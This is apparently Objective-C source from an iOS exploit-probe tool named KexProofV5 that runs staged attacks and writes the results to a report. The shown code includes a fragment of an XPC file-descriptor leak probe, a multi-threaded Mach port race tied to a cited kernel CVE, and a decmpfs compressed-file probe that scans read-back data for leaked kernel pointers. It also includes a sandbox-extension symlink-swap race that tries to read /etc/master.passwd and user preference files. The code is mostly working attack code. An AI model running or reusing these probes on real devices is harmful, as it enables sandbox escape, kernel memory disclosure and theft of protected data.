            [opOut addObject:[NSString stringWithFormat:@"%s=build_err", extraOps[i].tag]];
            continue;
        }
        b->figSetCFURL(opMsg, "CreationURL", (__bridge CFURLRef)sampleURL);
        b->dictSetU64(opMsg, "FileOpenOptions", 0);
        NSString *rt = nil;
        kp_xpc_t rep = KPSendFigMessage(b, conn, opMsg, 2.5, &rt);
        b->release(opMsg);
        if (rep && [rt isEqualToString:@"dictionary"]) {
            int64_t ec = b->dictGetI64(rep, ".ErrorReturn");
            kp_xpc_t det = b->dictGetVal(rep, "ByteStreamDetails");
            if (det) {
                int dfd = b->dictDupFd(det, "FileDescriptor");
                [opOut addObject:[NSString stringWithFormat:@"%s=DETAILS(fd=%d)", extraOps[i].tag, dfd]];
                if (dfd >= 0) close(dfd);
            } else {
                [opOut addObject:[NSString stringWithFormat:@"%s=%@", extraOps[i].tag, KPDescribeFigError(ec)]];
            }
            b->release(rep);
        } else {
            if (rep) b->release(rep);
            [opOut addObject:[NSString stringWithFormat:@"%s=%@", extraOps[i].tag, rt ?: @"nil"]];
        }
    }
    [report appendFormat:@"  extra opcodes on auth session: [%@]\n", [opOut componentsJoinedByString:@" | "]];

    if (b->xpcCancel) b->xpcCancel(conn);
    b->release(conn);
}

- (void)runKernelIPCProbeInto:(NSMutableString *)report {
    [report appendString:@"\n--- Phase 2: XNU ipc_port.c Request-Table Race (kern.ipc / CVE-2026-112507) ---\n"];
    [KPLog.shared append:@"[cinder] Phase 2: kern.ipc baseline + race start"];

    mach_port_t task = mach_task_self();
    mach_port_t bootstrap = MACH_PORT_NULL;
    kern_return_t bkr = task_get_special_port(task, TASK_BOOTSTRAP_PORT, &bootstrap);

    mach_port_name_array_t names = NULL;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t nameCnt = 0, typeCnt = 0;
    kern_return_t nkr = mach_port_names(task, &names, &nameCnt, &types, &typeCnt);
    if (names) vm_deallocate(task, (vm_address_t)(uintptr_t)names, nameCnt * sizeof(mach_port_name_t));
    if (types) vm_deallocate(task, (vm_address_t)(uintptr_t)types, typeCnt * sizeof(mach_port_type_t));

    [report appendFormat:@"  baseline: bootstrap=%s(%d) port=0x%x | port_names=%s(%d) count=%u\n",
     mach_error_string(bkr), bkr, bootstrap, mach_error_string(nkr), nkr, nameCnt];

    // Quick single-port notification capability check before the 4-worker race
    mach_port_name_t probePort = MACH_PORT_NULL;
    kern_return_t pAlloc = mach_port_allocate(task, MACH_PORT_RIGHT_RECEIVE, &probePort);
    if (pAlloc == KERN_SUCCESS) {
        mach_port_t prevSp = MACH_PORT_NULL, prevDn = MACH_PORT_NULL;
        kern_return_t krSp = mach_port_request_notification(
            task, probePort, MACH_NOTIFY_SEND_POSSIBLE, 1, probePort,
            (mach_msg_type_name_t)MACH_MSG_TYPE_MAKE_SEND, &prevSp);
        if (prevSp != MACH_PORT_NULL) mach_port_mod_refs(task, prevSp, MACH_PORT_RIGHT_SEND, -1);
        kern_return_t krDn = mach_port_request_notification(
            task, probePort, MACH_NOTIFY_DEAD_NAME, 0, probePort,
            (mach_msg_type_name_t)MACH_MSG_TYPE_MAKE_SEND, &prevDn);
        if (prevDn != MACH_PORT_NULL) mach_port_mod_refs(task, prevDn, MACH_PORT_RIGHT_SEND, -1);
        mach_port_urefs_t urefs = 0;
        if (mach_port_get_refs(task, probePort, MACH_PORT_RIGHT_SEND, &urefs) == KERN_SUCCESS && urefs > 0) {
            mach_port_mod_refs(task, probePort, MACH_PORT_RIGHT_SEND, -(mach_port_delta_t)urefs);
        }
        if (mach_port_destruct(task, probePort, 0, 0) != KERN_SUCCESS) {
            mach_port_destroy(task, probePort);
        }
        [report appendFormat:@"  single-port notify arm: SEND_POSSIBLE=%s(%d) DEAD_NAME=%s(%d)\n",
         mach_error_string(krSp), krSp, mach_error_string(krDn), krDn];
    } else {
        [report appendFormat:@"  single-port allocate failed: %s(%d)\n", mach_error_string(pAlloc), pAlloc];
    }

    KPIPCRaceState st;
    memset(&st, 0, sizeof(st));
    pthread_mutex_init(&st.lock, NULL);
    st.budget = KP_IPC_TOTAL_BUDGET;
    st.depth = 48;

    struct timespec start;
    clock_gettime(CLOCK_MONOTONIC, &start);
    st.deadline.tv_sec = start.tv_sec + 4;
    st.deadline.tv_nsec = start.tv_nsec;

    const int workers = 4;
    pthread_t threads[4];
    int created = 0;
    for (int i = 0; i < workers; i++) {
        if (pthread_create(&threads[i], NULL, KPIPCRaceWorker, &st) == 0) {
            created++;
        }
    }
    for (int i = 0; i < created; i++) {
        pthread_join(threads[i], NULL);
    }

    [report appendFormat:@"  race(4s, %d threads, depth=%d, budget=%d): ops=%ld alloc=%ld notify=%ld send=%ld dealloc=%ld budget_hit=%d refused=%ld\n",
     created, st.depth, KP_IPC_TOTAL_BUDGET, st.operations, st.allocations,
     st.notifications, st.sends, st.deallocations, st.budgetExhausted, st.notificationsRefused];

    if (st.nerrs > 0) {
        NSMutableArray<NSString *> *errList = [NSMutableArray array];
        for (int i = 0; i < st.nerrs; i++) {
            [errList addObject:[NSString stringWithFormat:@"%s(%d)x%ld", st.errNames[i], st.errCodes[i], st.errCounts[i]]];
        }
        [report appendFormat:@"  kernel errors: [%@]\n", [errList componentsJoinedByString:@", "]];
    } else {
        [report appendString:@"  kernel errors: none (all notifications/sends/teardowns returned KERN_SUCCESS)\n"];
    }
    pthread_mutex_destroy(&st.lock);
}

- (void)runDecmpfsProbeInto:(NSMutableString *)report {
    [report appendString:@"\n--- Phase 3: AppleFSCompressionTypeZlib Probe (kern.decmpfs / CVE-2026-113910) ---\n"];
    [KPLog.shared append:@"[cinder] Phase 3: kern.decmpfs start"];

    NSString *tmpPath = [NSTemporaryDirectory() stringByAppendingPathComponent:
                         [NSString stringWithFormat:@"kp5_decmpfs_%d.bin", getpid()]];
    const char *path = tmpPath.fileSystemRepresentation;

    typedef enum {
        KPDecmpfsModePlainFirst = 0,     // cinder27 style: write 0x41 data fork, then setxattr
        KPDecmpfsModeEmptyThenFlag = 1,  // 0-byte data fork -> setxattr -> chflags(UF_COMPRESSED)
        KPDecmpfsModeFlagThenXattr = 2,  // 0-byte data fork -> chflags(UF_COMPRESSED) -> setxattr
        KPDecmpfsModeType3Inline = 3     // 0-byte data fork -> type 3 inline -> chflags(UF_COMPRESSED)
    } KPDecmpfsMode;

    struct {
        const char *label;
        KPDecmpfsMode mode;
        int chunks;
        size_t produce;
        size_t uncompressed;
    } cases[] = {
        { "cinder_t4_4x4096",    KPDecmpfsModePlainFirst,    4, 4096, 4 * 65536 },
        { "cinder_t4_2x1",       KPDecmpfsModePlainFirst,    2,    1, 2 * 65536 },
        { "empty_t4_4x4096_flg", KPDecmpfsModeEmptyThenFlag, 4, 4096, 4 * 65536 },
        { "empty_t4_2x1_flg",    KPDecmpfsModeEmptyThenFlag, 2,    1, 2 * 65536 },
        { "flgFirst_t4_4x4096",  KPDecmpfsModeFlagThenXattr, 4, 4096, 4 * 65536 },
        { "empty_t3_16B_flg",    KPDecmpfsModeType3Inline,   1,   16,      4096 }
    };

    long totalPtrHits = 0;
    for (size_t idx = 0; idx < sizeof(cases) / sizeof(cases[0]); idx++) {
        unlink(path);
        int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (fd < 0) {
            [report appendFormat:@"  %s: create failed errno=%d (%s)\n", cases[idx].label, errno, strerror(errno)];
            continue;
        }
        if (cases[idx].mode == KPDecmpfsModePlainFirst) {
            uint8_t fill[4096];
            memset(fill, 0x41, sizeof(fill));
            size_t left = cases[idx].uncompressed;
            while (left > 0) {
                size_t take = left < sizeof(fill) ? left : sizeof(fill);
                if (write(fd, fill, take) != (ssize_t)take) break;
                left -= take;
            }
        }
        close(fd);

        NSData *xattrData = (cases[idx].mode == KPDecmpfsModeType3Inline)
            ? KPBuildDecmpfsType3(cases[idx].uncompressed, cases[idx].produce)
            : KPBuildDecmpfsType4(cases[idx].uncompressed, cases[idx].chunks, cases[idx].produce);

        int xrc = -1, xerr = 0, frc = -1, ferr = 0;
        if (cases[idx].mode == KPDecmpfsModeFlagThenXattr) {
            errno = 0;
            frc = chflags(path, UF_COMPRESSED);
            ferr = (frc == 0) ? 0 : errno;
            errno = 0;
            xrc = setxattr(path, "com.apple.decmpfs", xattrData.bytes, xattrData.length, 0, 0);
            xerr = (xrc == 0) ? 0 : errno;
        } else {
            errno = 0;
            xrc = setxattr(path, "com.apple.decmpfs", xattrData.bytes, xattrData.length, 0, 0);
            xerr = (xrc == 0) ? 0 : errno;
            if (cases[idx].mode != KPDecmpfsModePlainFirst) {
                errno = 0;
                frc = chflags(path, UF_COMPRESSED);
                ferr = (frc == 0) ? 0 : errno;
            }
        }

        struct stat st;
        memset(&st, 0, sizeof(st));
        int sres = stat(path, &st);

        NSMutableData *back = [NSMutableData data];
        int rfd = open(path, O_RDONLY);
        int rerr = (rfd >= 0) ? 0 : errno;
        if (rfd >= 0) {
            uint8_t chunk[65536];
            ssize_t got = 0;
            size_t cap = cases[idx].uncompressed + 65536;
            while (back.length < cap && (got = read(rfd, chunk, sizeof(chunk))) > 0) {
                [back appendBytes:chunk length:(NSUInteger)got];
            }
            if (got < 0) rerr = errno;
            close(rfd);
        }

        size_t nonFill = 0;
        size_t nonZeroNonFill = 0;
        long ptrHits = 0;
        NSMutableArray<NSString *> *samples = [NSMutableArray array];
        const uint8_t *bytes = (const uint8_t *)back.bytes;
        NSUInteger len = back.length;
        for (NSUInteger i = 0; i < len; i++) {
            if (bytes[i] != 0x41) {
                nonFill++;
                if (bytes[i] != 0x00) nonZeroNonFill++;
            }
        }
        if (len >= 8) {
            for (NSUInteger i = 0; i + 8 <= len; i += 8) {
                uint64_t v = 0;
                for (int k = 0; k < 8; k++) v |= ((uint64_t)bytes[i + (NSUInteger)k]) << (8 * k);
                if (v >= 0xFFFFFFE000000000ULL) {
                    ptrHits++;
                    if (samples.count < 4) {
                        [samples addObject:[NSString stringWithFormat:@"0x%016llx@+0x%lx",
                                            (unsigned long long)v, (unsigned long)i]];
                    }
                }
            }
        }
        totalPtrHits += ptrHits;

        [report appendFormat:@"  %-20s xattr=%d(%d) chflags=%d(%d) stat=(%d,sz=%lld,flg=0x%x) read=%luB err=%d non41=%zu nzNon41=%zu kptr=%ld\n",
         cases[idx].label, xrc, xerr, frc, ferr, sres,
         (long long)st.st_size, (unsigned)st.st_flags,
         (unsigned long)len, rerr, nonFill, nonZeroNonFill, ptrHits];
        if (samples.count > 0) {
            [report appendFormat:@"    candidates: [%@]\n", [samples componentsJoinedByString:@", "]];
        }
    }
    unlink(path);
    [report appendFormat:@"  decmpfs summary: total_kernel_ptr_candidates=%ld\n", totalPtrHits];
}

- (void)runSandboxSymlinkSwapInto:(NSMutableString *)report {
    [report appendString:@"\n--- Phase 4: sandbox_extension_issue_file Symlink Swap (sbx.toctou) ---\n"];
    [KPLog.shared append:@"[cinder] Phase 4: sbx.toctou start"];

    void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW);
    if (!h) h = dlopen("/usr/lib/libSystem.B.dylib", RTLD_NOW);
    KPSbxIssueFn issueFn = (KPSbxIssueFn)(h ? dlsym(h, "sandbox_extension_issue_file") : NULL);
    KPSbxConsumeFn consumeFn = (KPSbxConsumeFn)(h ? dlsym(h, "sandbox_extension_consume") : NULL);
    KPSbxReleaseFn releaseFn = (KPSbxReleaseFn)(h ? dlsym(h, "sandbox_extension_release") : NULL);
    if (!issueFn) issueFn = (KPSbxIssueFn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file");
    if (!consumeFn) consumeFn = (KPSbxConsumeFn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!releaseFn) releaseFn = (KPSbxReleaseFn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");

    if (!issueFn || !consumeFn || !releaseFn) {
        [report appendString:@"  sandbox_extension_* symbols unavailable\n"];
        return;
    }

    NSString *tmpDir = NSTemporaryDirectory();
    NSString *decoyPath = [tmpDir stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_sbx_decoy_%d", getpid()]];
    NSString *linkPath = [tmpDir stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_sbx_link_%d", getpid()]];
    const char *decoyC = decoyPath.fileSystemRepresentation;
    const char *linkC = linkPath.fileSystemRepresentation;

    NSArray<NSString *> *targets = @[
        @"/etc/passwd",
        @"/etc/group",
        @"/etc/hosts",
        @"/etc/protocols",
        @"/etc/services",
        @"/etc/master.passwd",
        @"/var/mobile/Library/Preferences/.GlobalPreferences.plist",
        @"/var/mobile/Library/UserConfigurationProfiles/PublicInfo/PublicEffectiveUserSettings.plist",
        @"/var/preferences/com.apple.networkd.plist",
        @"/private/etc/passwd",
        @"/private/var/mobile/Library/Preferences/.GlobalPreferences.plist"
    ];

    int bypassed = 0, noSandbox = 0, blocked = 0;
    for (NSString *target in targets) {
        const char *targetC = target.fileSystemRepresentation;
        [@"kexproofv5-decoy" writeToFile:decoyPath atomically:YES encoding:NSUTF8StringEncoding error:nil];
        unlink(linkC);
        if (symlink(decoyC, linkC) != 0) {
            [report appendFormat:@"  %@ -> symlink(decoy) failed errno=%d\n", target, errno];
            continue;
        }

        errno = 0;
        char *token = issueFn("com.apple.app-sandbox.read", linkC, 0);
        int issueErr = token ? 0 : errno;
        if (!token) {
            unlink(linkC);
            [report appendFormat:@"  %@ -> issue_file failed errno=%d (%s)\n", target, issueErr, strerror(issueErr)];
            continue;
        }

        unlink(linkC);
        if (symlink(targetC, linkC) != 0) {
            free(token);
            [report appendFormat:@"  %@ -> symlink(target) failed errno=%d\n", target, errno];
            continue;
        }

        errno = 0;
        int64_t handle = consumeFn(token);
        int consumeErr = (handle < 0) ? errno : 0;

        ssize_t swapBytes = 0;
        int swapErr = 0;
        uint8_t buf[256];
        memset(buf, 0, sizeof(buf));
        errno = 0;
        int sfd = open(linkC, O_RDONLY);
        if (sfd >= 0) {
            uint8_t tmp[4096];
            ssize_t r = 0;
            while ((r = read(sfd, tmp, sizeof(tmp))) > 0) {
                if (swapBytes == 0) {
                    size_t cpy = (size_t)r < sizeof(buf) ? (size_t)r : sizeof(buf);
                    memcpy(buf, tmp, cpy);
                }
                swapBytes += r;
                if (swapBytes >= 262144) break;
            }
            if (r < 0) swapErr = errno;
            close(sfd);
        } else {
            swapErr = errno;
        }

        if (handle > 0) releaseFn(handle);
        free(token);

        ssize_t directBytes = 0;
        int directErr = 0;
        errno = 0;
        int dfd = open(targetC, O_RDONLY);
        if (dfd >= 0) {
            uint8_t tmp[4096];
            ssize_t r = 0;
            while ((r = read(dfd, tmp, sizeof(tmp))) > 0) {
                directBytes += r;
                if (directBytes >= 262144) break;
            }
            if (r < 0) directErr = errno;
            close(dfd);
        } else {
            directErr = errno;
        }

        unlink(linkC);
        unlink(decoyC);

        const char *verdict = "EMPTY";
        if (swapBytes > 0 && directErr != 0) {
            verdict = "BYPASSED";
            bypassed++;
        } else if (swapBytes > 0 && directBytes > 0) {
            verdict = "NO_SANDBOX";
            noSandbox++;
        } else if (swapBytes == 0 && directErr != 0) {
            verdict = "BLOCKED";
            blocked++;
        }

        [report appendFormat:@"  %-56s -> %s (handle=%lld cerr=%d swap=%zdB/err=%d direct=%zdB/err=%d)\n",
         target.UTF8String, verdict, (long long)handle, consumeErr, swapBytes, swapErr, directBytes, directErr];
    }

    [report appendFormat:@"  sbx.toctou summary: bypassed=%d no_sandbox=%d blocked=%d\n",
     bypassed, noSandbox, blocked];
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV5 · Cinder27 Surface Probes ===\n"];
    [report appendFormat:@"iOS %@ uid=%d euid=%d pid=%d\n",
     UIDevice.currentDevice.systemVersion, getuid(), geteuid(), getpid()];

    [self runFigXPCCmFdLeakInto:report];
    [self runKernelIPCProbeInto:report];
    [self runDecmpfsProbeInto:report];
    [self runSandboxSymlinkSwapInto:report];

    [report appendString:@"\nVERDICT: CINDER_PROBES_COMPLETE\n"];
    return report;
}

@end
